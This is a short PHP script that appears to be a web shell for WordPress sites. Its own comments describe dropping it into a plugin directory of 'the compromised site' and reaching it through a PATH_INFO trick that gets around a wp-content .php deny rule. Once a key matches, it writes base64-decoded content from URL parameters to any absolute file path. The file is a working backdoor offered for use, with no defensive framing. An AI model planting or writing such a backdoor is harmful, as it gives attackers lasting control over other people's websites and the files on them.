<?php
/* write-file helper: ?k=KEY&p=<abs path>&d=<base64 content>
   drop into any existing plugin dir of the compromised site, trigger via
   /wp-content/plugins/<dir>/wr.php/x  (PATH_INFO bypasses the wp-content .php deny) */
$K = 'CHANGE_ME_KEY';
if (($_GET['k'] ?? '') !== $K) { http_response_code(403); exit('no'); }
header('Content-Type: text/plain; charset=utf-8');
$p = $_GET['p'] ?? '';
$d = base64_decode($_GET['d'] ?? '');
if ($p === '') { echo "no path" . PHP_EOL; exit; }
$n = file_put_contents($p, $d);
echo "WROTE=" . var_export($n, true) . PHP_EOL;
$e = error_get_last();
echo "ERR=" . ($e ? $e['message'] : 'none') . PHP_EOL;
